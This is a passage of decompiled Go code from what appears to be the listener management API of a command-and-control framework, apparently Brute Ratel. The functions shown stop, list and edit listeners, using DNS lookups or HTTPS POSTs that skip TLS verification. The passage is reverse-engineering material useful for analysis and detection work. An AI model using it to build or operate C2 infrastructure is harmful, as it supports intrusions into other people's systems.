  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
  {
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
    v17 = v105;
    v16 = v121;
  }
  v156 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, qword_B59100, v16, v17);
  v101 = v156._1;
  v18 = *(RTYPE **)v156._0;
  v103 = *(RTYPE **)v156._0;
  v19 = *(_QWORD *)(v156._0 + 8LL);
  v118 = v19;
  v20 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( v20 != 0 )
  {
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v20);
    v18 = v103;
    v101 = v156._1;
    v19 = v118;
  }
  if ( v101 == 0 )
  {
    v55 = 0;
    goto LABEL_137;
  }
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
  {
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
    v18 = v103;
    v19 = v118;
  }
  if ( v18 != &`RTYPE_map[string]interface {}` )
    v19 = 0;
  v117 = v19;
  v21 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( (_DWORD)v21 != 0 )
  {
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v21);
    v22 = v103 == &`RTYPE_map[string]interface {}`;
    v19 = v117;
  }
  else
  {
    v22 = v18 == &`RTYPE_map[string]interface {}`;
  }
  if ( !v22 )
  {
    v55 = 0;
    goto LABEL_137;
  }
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
  {
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
    v19 = v117;
  }
  v23 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v19, "host", 4);
  if ( (RTYPE *)*v23 != &RTYPE_string )
    runtime.panicdottypeE(*v23, &RTYPE_string, &`RTYPE_interface {}`);
  v24 = (uint8 **)v23[1];
  v122 = *v24;
  v106 = (__int64)v24[1];
  v25 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v117, "port", 4);
  if ( (RTYPE *)*v25 != &RTYPE_string )
    runtime.panicdottypeE(*v25, &RTYPE_string, &`RTYPE_interface {}`);
  v26 = (uint8 **)v25[1];
  v120 = *v26;
  v104 = (__int64)v26[1];
  if ( *(RTYPE **)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v117, "dnshost-lntdll", 7) == &RTYPE_string )
  {
    v27 = (char *)&unk_84C150;
    v28 = 3;
  }
  else
  {
    v27 = "http";
    v28 = 4;
  }
  v29 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( (_DWORD)v29 != 0 )
  {
    v108 = v28;
    v124 = v27;
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v29);
    v27 = v124;
    v28 = v108;
  }
  if ( v28 == 3 && *(_WORD *)v27 == 28260 && v27[2] == 115 )
  {
    if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
      `sync.(*Mutex).lockSlow`(&stru_B898E8);
    v30 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v117, "dnshost-lntdll", 7);
    if ( *(RTYPE **)v30 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v30, &RTYPE_string, &`RTYPE_interface {}`);
    v161 = strings.genSplit(**(_QWORD **)(v30 + 8), *(_QWORD *)(*(_QWORD *)(v30 + 8) + 8LL), &unk_90EFE0, 1, 0, -1);
    v115 = (__int64 *)v161._0;
    v31 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v117, "idleA", 5);
    if ( (RTYPE *)*v31 != &RTYPE_string )
      runtime.panicdottypeE(*v31, &RTYPE_string, &`RTYPE_interface {}`);
    v32 = (__int64 *)v31[1];
    v127 = *v32;
    v111 = v32[1];
    v33 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( v33 != 0 )
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v33);
    p_net.Resolver = (net.Resolver *)runtime.newobject(&RTYPE_net.Resolver);
    p_net.Resolver->PreferGo = true;
    v151 = ($03F2792778FA7604B9D9DABBD67D07FB *)runtime.newobject(&RTYPE_$03F2792778FA7604B9D9DABBD67D07FB);
    v151->.F = (uintptr)main.br_stoplistener.func1;
    v151->listener_host2_kill.len = v106;
    if ( dword_B89DB0 != 0 )
    {
      v36 = runtime.gcWriteBarrier1();
      v35 = v122;
      *v36 = v122;
    }
    else
    {
      v35 = v122;
    }
    v151->listener_host2_kill.str = v35;
    v151->listener_port2_kill.len = v104;
    if ( dword_B89DB0 != 0 )
    {
      v39 = runtime.gcWriteBarrier3();
      v37 = v120;
      *v39 = v120;
      v39[1] = v151;
      v38 = p_net.Resolver;
      v39[2] = p_net.Resolver->Dial;
    }
    else
    {
      v37 = v120;
      v38 = p_net.Resolver;
    }
    v151->listener_port2_kill.str = v37;
    v38->Dial = (`PTR_func(context.Context, string, string) (net.Conn, error)`)v151;
    memset(v136, 0, sizeof(v136));
    v136[0] = v139;
    v136[1] = v141;
    v136[2] = &unk_90F040;
    v136[3] = 1;
    v136[4] = v143;
    v136[5] = v145;
    v136[6] = &unk_90F040;
    v136[7] = 1;
    v136[8] = "c0d817e3675adf34f1839e58e46ecb63.";
    v136[9] = 33;
    if ( v161._1 == 0 )
      runtime.panicIndex(0, v34, 0);
    v40 = *v115;
    v136[11] = v115[1];
    v136[10] = v40;
    v157 = runtime.concatstrings(0, v136, 6, 6);
    v164 = `net.(*Resolver).LookupHost`(
             p_net.Resolver,
             `go.itab.*context.backgroundCtx,*context.Context`,
             &unk_B89820,
             v157._0,
             v157._1);
    if ( v164._3 != 0 )
    {
      v116 = runtime.makemap_small(v164._0);
      v56 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v116, "access", 6);
      *v56 = &RTYPE_bool;
      if ( dword_B89DB0 != 0 )
      {
        v57 = (void *)v56[1];
        *runtime.gcWriteBarrier1() = v57;
      }
      v56[1] = &unk_B2D6C8;
      v58 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v116, "status", 6);
      *v58 = &RTYPE_bool;
      if ( dword_B89DB0 != 0 )
      {
        v59 = (void *)v58[1];
        *runtime.gcWriteBarrier1() = v59;
      }
      v58[1] = &unk_B2D6C0;
      v131 = runtime.convTstring(v121, v105);
      v60 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v116, "listener", 8);
      *v60 = &RTYPE_string;
      if ( dword_B89DB0 != 0 )
      {
        v62 = runtime.gcWriteBarrier2();
        v61 = v131;
        *v62 = (void *)v131;
        v62[1] = (void *)v60[1];
      }
      else
      {
        v61 = v131;
      }
      v60[1] = v61;
      v131 = runtime.convT64(v114);
      v51 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v116, "task", 4);
      *v51 = &RTYPE_int;
      if ( dword_B89DB0 == 0 )
      {
        v52 = v131;
        goto LABEL_72;
      }
      goto LABEL_71;
    }
    if ( v164._1 == 0 )
      runtime.panicIndex(0, 0, 0);
    v41 = *(_QWORD *)(v164._0 + 8LL);
    if ( v41 == v111 && (unsigned __int8)runtime.memequal(*(_QWORD *)v164._0, v127, v41) != 0 )
    {
      if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
        `sync.(*Mutex).lockSlow`(&stru_B898E8);
      runtime.mapdelete_faststr(&`RTYPE_map[string]interface {}`, qword_B59108, v121, v105);
      v42 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
      if ( (_DWORD)v42 != 0 )
        `sync.(*Mutex).unlockSlow`(&stru_B898E8, v42);
      v43 = time.Sleep(1000000000);
      v116 = runtime.makemap_small(v43);
      v44 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v116, "access", 6);
      *v44 = &RTYPE_bool;
      if ( dword_B89DB0 != 0 )
      {
        v45 = (void *)v44[1];
        *runtime.gcWriteBarrier1() = v45;
      }
      v44[1] = &unk_B2D6C8;
      v46 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v116, "status", 6);
      *v46 = &RTYPE_bool;
      if ( dword_B89DB0 != 0 )
      {
        v47 = (void *)v46[1];
        *runtime.gcWriteBarrier1() = v47;
      }
      v46[1] = &unk_B2D6C8;
      v131 = runtime.convTstring(v121, v105);
      v48 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v116, "listener", 8);
      *v48 = &RTYPE_string;
      if ( dword_B89DB0 != 0 )
      {
        v50 = runtime.gcWriteBarrier2();
        v49 = v131;
        *v50 = (void *)v131;
        v50[1] = (void *)v48[1];
      }
      else
      {
        v49 = v131;
      }
      v48[1] = v49;
      v131 = runtime.convT64(v114);
      v51 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v116, "task", 4);
      *v51 = &RTYPE_int;
      if ( dword_B89DB0 == 0 )
      {
        v52 = v131;
LABEL_72:
        v51[1] = v52;
        return main.write_websocket(v132, v116);
      }
LABEL_71:
      v53 = runtime.gcWriteBarrier2();
      v52 = v131;
      *v53 = (void *)v131;
      v53[1] = (void *)v51[1];
      goto LABEL_72;
    }
    v55 = 0;
    goto LABEL_137;
  }
  v131 = runtime.convTstring(v139, v141);
  v63 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, *v134, "user", 4);
  *v63 = &RTYPE_string;
  if ( dword_B89DB0 != 0 )
  {
    v65 = runtime.gcWriteBarrier2();
    v64 = v131;
    *v65 = (void *)v131;
    v65[1] = (void *)v63[1];
  }
  else
  {
    v64 = v131;
  }
  v63[1] = v64;
  v131 = runtime.convTstring(v143, v145);
  v66 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, *v134, "token", 5);
  *v66 = &RTYPE_string;
  if ( dword_B89DB0 != 0 )
  {
    v68 = runtime.gcWriteBarrier2();
    v67 = v131;
    *v68 = (void *)v131;
    v68[1] = (void *)v66[1];
  }
  else
  {
    v67 = v131;
  }
  v66[1] = v67;
  v158 = runtime.concatstring5(
           0,
           (unsigned int)"https://",
           8,
           (_DWORD)v122,
           v106,
           (unsigned int)&unk_90EFD8,
           1,
           (_DWORD)v120,
           v104,
           (__int64)"/c0d817e3675adf34f1839e58e46ecb63",
           33);
  v123 = v158._0;
  v107 = v158._1;
  v69 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v117, &unk_84C0FF, 3);
  if ( *(RTYPE **)v69 != &RTYPE_bool )
    runtime.panicdottypeE(*(_QWORD *)v69, &RTYPE_bool, &`RTYPE_interface {}`);
  if ( **(_BYTE **)(v69 + 8) != 0 )
  {
    v70 = v107;
    v71 = v123;
  }
  else
  {
    v159 = runtime.concatstring5(
             0,
             (unsigned int)"http://",
             7,
             (_DWORD)v122,
             v106,
             (unsigned int)&unk_90EFD8,
             1,
             (_DWORD)v120,
             v104,
             (__int64)"/c0d817e3675adf34f1839e58e46ecb63",
             33);
    v71 = v159._0;
    v70 = v159._1;
  }
  v123 = v71;
  v107 = v70;
  `p_net/http.Transport` = (`net/http.Transport` *)runtime.newobject(&`RTYPE_net/http.Transport`);
  `p_crypto/tls.Config` = (`crypto/tls.Config` *)runtime.newobject(&`RTYPE_crypto/tls.Config`);
  `p_crypto/tls.Config`->InsecureSkipVerify = true;
  if ( dword_B89DB0 != 0 )
  {
    v73 = runtime.gcWriteBarrier2();
    *v73 = `p_crypto/tls.Config`;
    v72 = `p_net/http.Transport`;
    v73[1] = `p_net/http.Transport`->TLSClientConfig;
  }
  else
  {
    v72 = `p_net/http.Transport`;
  }
  v72->TLSClientConfig = `p_crypto/tls.Config`;
  `p_net/http.Client` = (`net/http.Client` *)runtime.newobject(&`RTYPE_net/http.Client`);
  `p_net/http.Client`->Transport.tab = `go.itab.*http.Transport,*http.RoundTripper`;
  if ( dword_B89DB0 != 0 )
  {
    v75 = runtime.gcWriteBarrier1();
    v74 = `p_net/http.Transport`;
    *v75 = `p_net/http.Transport`;
  }
  else
  {
    v74 = `p_net/http.Transport`;
  }
  v126 = `p_net/http.Client`;
  `p_net/http.Client`->Transport.data = v74;
  v162 = `encoding/json.Marshal`(&`RTYPE_*map[string]interface {}`, v134);
  v109 = v162._1;
  v110 = v162._2;
  v125 = (uint8 *)v162._0;
  p_bytes.Buffer = (bytes.Buffer *)runtime.newobject(&RTYPE_bytes.Buffer);
  p_bytes.Buffer->buf.len = v109;
  p_bytes.Buffer->buf.cap = v110;
  if ( dword_B89DB0 != 0 )
  {
    v77 = runtime.gcWriteBarrier1();
    v76 = v125;
    *v77 = v125;
  }
  else
  {
    v76 = v125;
  }
  p_bytes.Buffer->buf.array = v76;
  v160 = `net/http.(*Client).Post`(
           v126,
           v123,
           v107,
           "application/json",
           16,
           `go.itab.*bytes.Buffer,*io.Reader`,
           p_bytes.Buffer);
  if ( v160._1 != 0 )
    return main.write_websocket(v132, v116);
  v78 = *(_QWORD *)(v160._0 + 64LL);
  v79 = *(_QWORD *)(v160._0 + 72LL);
  v135[0] = main.br_stoplistener.func2;
  v135[1] = v78;
  v135[2] = v79;
  v137 = (__int64 (**)(void))v135;
  v80 = *(_QWORD *)(v160._0 + 64LL);
  v129 = *(_QWORD *)(v160._0 + 72LL);
  v81 = runtime.convI2I(&RTYPE_io.Reader, v80);
  All = io.ReadAll(v81, v129);
  if ( All._3 != 0 )
  {
    v100 = main.write_websocket(v132, v116);
    return ((__int64 (__golang *)(__int64))*v137)(v100);
  }
  v112 = All._1;
  v128 = All._0;
  v113 = All._2;
  v133 = (`map[string]interface {}` *)runtime.newobject(&`RTYPE_map[string]interface {}`);
  v82 = runtime.makemap_small(v133);
  if ( dword_B89DB0 != 0 )
  {
    v84 = runtime.gcWriteBarrier2();
    *v84 = (void *)v82;
    v83 = v133;
    v84[1] = *v133;
  }
  else
  {
    v83 = v133;
  }
  *v83 = (`map[string]interface {}`)v82;
  if ( `encoding/json.Unmarshal`(v128, v112, v113, &`RTYPE_*map[string]interface {}`) != 0 )
    return (*v137)();
  if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, *v133, "access", 6)._1 != 0 )
  {
    v85 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, *v133, "access", 6);
    if ( *(RTYPE **)v85 != &RTYPE_bool )
      runtime.panicdottypeE(*(_QWORD *)v85, &RTYPE_bool, &`RTYPE_interface {}`);
    if ( **(_BYTE **)(v85 + 8) != 0 )
    {
      v86 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, *v133, "status", 6);
      if ( *(RTYPE **)v86 != &RTYPE_bool )
        runtime.panicdottypeE(*(_QWORD *)v86, &RTYPE_bool, &`RTYPE_interface {}`);
      if ( **(_BYTE **)(v86 + 8) != 0 )
      {
        time.Sleep(1000000000);
        if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
          `sync.(*Mutex).lockSlow`(&stru_B898E8);
        v87 = runtime.mapdelete_faststr(&`RTYPE_map[string]interface {}`, qword_B59108, v121, v105);
        v88 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
        if ( (_DWORD)v88 != 0 )
          v87 = `sync.(*Mutex).unlockSlow`(&stru_B898E8, v88);
        v116 = runtime.makemap_small(v87);
        v131 = runtime.convTstring(v121, v105);
        v89 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v116, "listener", 8);
        *v89 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v91 = runtime.gcWriteBarrier2();
          v90 = v131;
          *v91 = (void *)v131;
          v91[1] = (void *)v89[1];
        }
        else
        {
          v90 = v131;
        }
        v89[1] = v90;
        v92 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v116, "access", 6);
        *v92 = &RTYPE_bool;
        if ( dword_B89DB0 != 0 )
        {
          v93 = (void *)v92[1];
          *runtime.gcWriteBarrier1() = v93;
        }
        v92[1] = &unk_B2D6C8;
        v94 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v116, "status", 6);
        *v94 = &RTYPE_bool;
        if ( dword_B89DB0 != 0 )
        {
          v95 = (void *)v94[1];
          *runtime.gcWriteBarrier1() = v95;
        }
        v94[1] = &unk_B2D6C8;
        v131 = runtime.convT64(v114);
        v96 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v116, "task", 4);
        *v96 = &RTYPE_int;
        if ( dword_B89DB0 != 0 )
        {
          v98 = runtime.gcWriteBarrier2();
          v97 = v131;
          *v98 = (void *)v131;
          v98[1] = (void *)v96[1];
        }
        else
        {
          v97 = v131;
        }
        v96[1] = v97;
        v99 = main.write_websocket(v132, v116);
        return ((__int64 (__golang *)(__int64))*v137)(v99);
      }
    }
  }
  v55 = 1;
  goto LABEL_137;
}


/* ---- main.br_stoplistener.func1  @ ./brute_listener_api.go:2725  ---- */


/* ---- main.br_stoplistener.func2  @ ./brute_listener_api.go:2780  ---- */


/* ---- main.br_listlistener  @ ./brute_listener_api.go:2822  ---- */
// main.br_listlistener
__int64 __golang main.br_listlistener(__int64 a1, __int64 a2)
{
  __int64 v2; // r14
  __int64 v3; // rax
  _QWORD *v4; // rax
  void *v5; // rdx
  _QWORD *v6; // rax
  void *v7; // rcx
  _QWORD *v8; // rax
  __int64 v9; // rdx
  void **v10; // r11
  _QWORD *v11; // rax
  __int64 v12; // rcx
  void **v13; // r11
  __int64 v14; // rbx
  __int64 v16; // [rsp+0h] [rbp-30h]
  __int64 v17; // [rsp+8h] [rbp-28h]
  __int64 v18; // [rsp+10h] [rbp-20h]
  __int64 v19; // [rsp+18h] [rbp-18h]
  __int64 v20; // [rsp+20h] [rbp-10h]
  _UNKNOWN *retaddr; // [rsp+30h] [rbp+0h] BYREF
  __int64 v22; // [rsp+38h] [rbp+8h]
  __int64 v23; // [rsp+40h] [rbp+10h]

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v2 + 16) )
  {
    v22 = a1;
    v23 = a2;
    runtime.morestack_noctxt(a1);
    a1 = v22;
    a2 = v23;
  }
  v20 = a2;
  v16 = a1;
  v3 = (unsigned int)__sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1);
  if ( (_DWORD)v3 != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
  v17 = runtime.makemap_small(v3);
  v4 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v17, "access", 6);
  *v4 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v5 = (void *)v4[1];
    *runtime.gcWriteBarrier1() = v5;
  }
  v4[1] = &unk_B2D6C8;
  v6 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v17, "status", 6);
  *v6 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v7 = (void *)v6[1];
    *runtime.gcWriteBarrier1() = v7;
  }
  v6[1] = &unk_B2D6C8;
  v19 = runtime.convT64(v16);
  v8 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v17, "task", 4);
  *v8 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v10 = runtime.gcWriteBarrier2();
    v9 = v19;
    *v10 = (void *)v19;
    v10[1] = (void *)v8[1];
  }
  else
  {
    v9 = v19;
  }
  v8[1] = v9;
  v18 = qword_B59100;
  v11 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v17, "listeners", 9);
  *v11 = &`RTYPE_map[string]interface {}`;
  if ( dword_B89DB0 != 0 )
  {
    v13 = runtime.gcWriteBarrier2();
    v12 = v18;
    *v13 = (void *)v18;
    v13[1] = (void *)v11[1];
  }
  else
  {
    v12 = v18;
  }
  v11[1] = v12;
  v14 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( (_DWORD)v14 != 0 )
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v14);
  return main.write_websocket(v20, v17);
}


/* ---- main.br_edit_listener  @ ./brute_listener_api.go:2834  ---- */
// main.br_edit_listener
__int64 __golang main.br_edit_listener(__int64 a1, __int64 a2, __int64 a3)
{
  __int64 v3; // r14
  _QWORD *v4; // rax
  void *v5; // rdx
  _QWORD *v6; // rax
  void *v7; // rcx
  _QWORD *v8; // rax
  __int64 v9; // rdx
  void **v10; // r11
  __int64 *v11; // rdx
  __int64 v12; // r8
  __int64 v13; // rdx
  __int64 v14; // rsi
  _QWORD *v15; // rax
  void *v16; // rcx
  _QWORD *v17; // rax
  void *v18; // rdx
  void **v19; // r11
  _QWORD *v20; // rax
  __int64 v21; // rsi
  void **v22; // r11
  unsigned __int64 v23; // rax
  __int64 v24; // rcx
  __int64 i; // rdx
  __int64 v26; // rsi
  __int64 *v27; // rdx
  __int64 v28; // r8
  __int64 v29; // rdx
  unsigned __int64 v30; // rcx
  __int64 v31; // rax
  __int64 v32; // rbx
  __int64 v33; // rdx
  void *v34; // rsi
  void **v35; // r11
  __int64 v36; // rbx
  _QWORD *v37; // rax
  __int64 v38; // rcx
  void **v39; // r11
  __int64 v41; // [rsp+50h] [rbp-E0h]
  __int64 v42; // [rsp+58h] [rbp-D8h]
  __int64 v43; // [rsp+60h] [rbp-D0h]
  __int64 v44; // [rsp+60h] [rbp-D0h]
  unsigned __int64 v45; // [rsp+68h] [rbp-C8h]
  unsigned __int64 v46; // [rsp+68h] [rbp-C8h]
  __int64 v47; // [rsp+70h] [rbp-C0h]
  __int64 v48; // [rsp+78h] [rbp-B8h]
  __int64 v49; // [rsp+80h] [rbp-B0h]
  __int64 v50; // [rsp+88h] [rbp-A8h]
  void *v51; // [rsp+90h] [rbp-A0h] BYREF
  __int64 v52; // [rsp+98h] [rbp-98h]
  void *v53; // [rsp+A0h] [rbp-90h]
  __int64 v54; // [rsp+A8h] [rbp-88h]
  __int64 v55; // [rsp+B0h] [rbp-80h]
  __int64 v56; // [rsp+B8h] [rbp-78h]
  __int64 v57; // [rsp+C0h] [rbp-70h]
  _QWORD v58[13]; // [rsp+C8h] [rbp-68h] BYREF
  __int64 v59; // [rsp+138h] [rbp+8h]
  __int64 v60; // [rsp+140h] [rbp+10h]
  __int64 v61; // [rsp+148h] [rbp+18h]
  __QWORD__BYTE v62; // 0:kr00_16.16
  __QWORD__BYTE v63; // 0:kr10_16.16
  __QWORD__BYTE v64; // 0:kr20_16.16

  while ( (unsigned __int64)&v51 <= *(_QWORD *)(v3 + 16) )
  {
    v59 = a1;
    v60 = a2;
    v61 = a3;
    runtime.morestack_noctxt(a1);
    a1 = v59;
    a2 = v60;
    a3 = v61;
  }
  v57 = a2;
  v56 = a3;
  v48 = a1;
  v49 = runtime.makemap_small(a1);
  v4 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v49, "access", 6);
  *v4 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v5 = (void *)v4[1];
    *runtime.gcWriteBarrier1() = v5;
  }
  v4[1] = &unk_B2D6C8;
  v6 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v49, "status", 6);
  *v6 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v7 = (void *)v6[1];
    *runtime.gcWriteBarrier1() = v7;
  }
  v6[1] = &unk_B2D6C0;
  v55 = runtime.convT64(v48);
  v8 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v49, "task", 4);
  *v8 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v10 = runtime.gcWriteBarrier2();
    v9 = v55;
    *v10 = (void *)v55;
    v10[1] = (void *)v8[1];
  }
  else
  {
    v9 = v55;
  }
  v8[1] = v9;
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
  v62 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v56, "listener_name", 13);
  if ( v62._1 != 0 )
  {
    if ( *(RTYPE **)v62._0 == &RTYPE_string )
    {
      v11 = *(__int64 **)(v62._0 + 8LL);
      v12 = *v11;
      v13 = v11[1];
    }
    else
    {
      v13 = 0;
      v12 = 0;
    }
    if ( *(RTYPE **)v62._0 == &RTYPE_string )
    {
      v41 = v13;
      v50 = v12;
      v63 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, qword_B59100, v12, v13);
      v14 = *(_QWORD *)v63._0;
      if ( v63._1 != 0 )
      {
        v51 = *(void **)(v63._0 + 8LL);
        v42 = v14;
        v15 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v49, "status", 6);
        *v15 = &RTYPE_bool;
        if ( dword_B89DB0 != 0 )
        {
          v16 = (void *)v15[1];
          *runtime.gcWriteBarrier1() = v16;
        }
        v15[1] = &unk_B2D6C8;
        v54 = runtime.makemap_small(v15);
        v17 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v54, v50, v41);
        *v17 = v42;
        if ( dword_B89DB0 != 0 )
        {
          v19 = runtime.gcWriteBarrier2();
          v18 = v51;
          *v19 = v51;
          v19[1] = (void *)v17[1];
        }
        else
        {
          v18 = v51;
        }
        v17[1] = v18;
        v20 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v49, "listener", 8);
        *v20 = &`RTYPE_map[string]interface {}`;
        if ( dword_B89DB0 != 0 )
        {
          v22 = runtime.gcWriteBarrier2();
          v21 = v54;
          *v22 = (void *)v54;
          v22[1] = (void *)v20[1];
        }
        else
        {
          v21 = v54;
        }
        v20[1] = v21;
      }
    }
  }
  memset(v58, 0, 96);
  runtime.mapiterinit(&`RTYPE_map[string]interface {}`, qword_B59108, v58);
  v23 = 0;
  v24 = 0;
  for ( i = 0; ; i = v43 )
  {
    v46 = v23;
    v44 = i;
    v52 = v24;
    if ( v58[0] == 0 )
      break;
    v26 = *(_QWORD *)(v58[0] + 8LL);
    if ( *(RTYPE **)v58[1] != &`RTYPE_map[string]interface {}` )
      runtime.panicdottypeE(*(_QWORD *)v58[1], &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
    v53 = *(void **)v58[0];
    v47 = v26;
    v64 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, *(_QWORD *)(v58[1] + 8LL), "type", 4);
    if ( v64._1 != 0 )
    {
      if ( *(RTYPE **)v64._0 != &RTYPE_string )
        runtime.panicdottypeE(*(_QWORD *)v64._0, &RTYPE_string, &`RTYPE_interface {}`);
      v27 = *(__int64 **)(v64._0 + 8LL);
      v28 = v27[1];
      v29 = *v27;
      if ( v28 != 4 || *(_DWORD *)v29 != 1347703880 )
      {
        if ( v28 != 3 )
        {
          v30 = v46;
          v32 = v44;
          v31 = v52;
          goto LABEL_27;
        }
        if ( *(_WORD *)v29 != 20292 )
        {
          v30 = v46;
          v32 = v44;
          v31 = v52;
          goto LABEL_27;
        }
        if ( *(_BYTE *)(v29 + 2) != 72 )
        {
          v30 = v46;
          v32 = v44;
          v31 = v52;
          goto LABEL_27;
        }
      }
      v30 = v46;
      if ( v46 < v44 + 1 )
      {
        v31 = runtime.growslice(1, &RTYPE_string);
      }
      else
      {
        v31 = v52;
        v32 = v44 + 1;
      }
      v33 = 16 * (v32 - 1);
      *(_QWORD *)(v31 + v33 + 8) = v47;
      if ( dword_B89DB0 != 0 )
      {
        v35 = runtime.gcWriteBarrier2();
        v34 = v53;
        *v35 = v53;
        v35[1] = *(void **)(v31 + v33);
      }
      else
      {
        v34 = v53;
      }
      *(_QWORD *)(v31 + v33) = v34;
    }
    else
    {
      v32 = v44;
      v30 = v46;
      v31 = v52;
    }
LABEL_27:
    v43 = v32;
    v52 = v31;
    v45 = v30;
    runtime.mapiternext(v58);
    v23 = v45;
    v24 = v52;
  }
  v36 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( (_DWORD)v36 != 0 )
  {
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v36);
    v23 = v46;
    v24 = v52;
    i = v44;
  }
  v55 = runtime.convTslice(v24, i, v23);
  v37 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v49, "profile_list", 12);
  *v37 = &`RTYPE_[]string`;
  if ( dword_B89DB0 != 0 )
  {
    v39 = runtime.gcWriteBarrier2();
    v38 = v55;
    *v39 = (void *)v55;
    v39[1] = (void *)v37[1];
  }
  else
  {
    v38 = v55;
  }
  v37[1] = v38;
  return main.write_websocket(v57, v49);
}


/* ---- main.verify_listener_uri  @ ./brute_listener_api.go:2864  ---- */
// main.verify_listener_uri
__int64 __golang main.verify_listener_uri(__int64 a1)
{
  __int64 v1; // r14
  _QWORD *v2; // rax
  _QWORD *v3; // rax
  _QWORD *v4; // rax
  _QWORD *v5; // rax
  __int64 v6; // rax
  __int64 v7; // rbx
  __int64 v9; // rbx
  __int64 v10; // [rsp+0h] [rbp-10h]
  _UNKNOWN *retaddr; // [rsp+10h] [rbp+0h] BYREF
  __int64 v12; // [rsp+18h] [rbp+8h]
  __QWORD__BYTE v13; // 0:kr00_16.16
  __QWORD__BYTE v14; // 0:kr10_16.16
  __QWORD__BYTE v15; // 0:kr20_16.16
  __QWORD__BYTE v16; // 0:kr30_16.16

